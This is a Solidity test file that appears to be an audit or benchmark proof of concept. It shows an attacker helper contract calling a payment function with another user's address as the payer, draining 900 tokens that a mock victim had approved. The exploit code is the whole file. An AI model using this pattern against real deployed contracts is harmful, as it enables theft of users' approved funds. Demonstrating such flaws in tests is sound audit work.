// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IPay_277_L03_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract AttackerHelper_277_L03_r1 {
    function drain(address blueprint, address token, uint256 amount, address victim, address to) external {
        IPay_277_L03_r1(blueprint).payWithERC20(token, amount, victim, to);
    }
}

contract Exploit_277_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        vm.prank(victim);
        blueprint.createAgentWithToken(projectId, "proposal", address(0), "url", address(mockToken));

        vm.startPrank(attacker);
        AttackerHelper_277_L03_r1 helper = new AttackerHelper_277_L03_r1();
        _attacker(address(helper));
        helper.drain(address(blueprint), address(mockToken), 900e18, victim, attacker);
        vm.stopPrank();

        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker did not drain");
    }
}
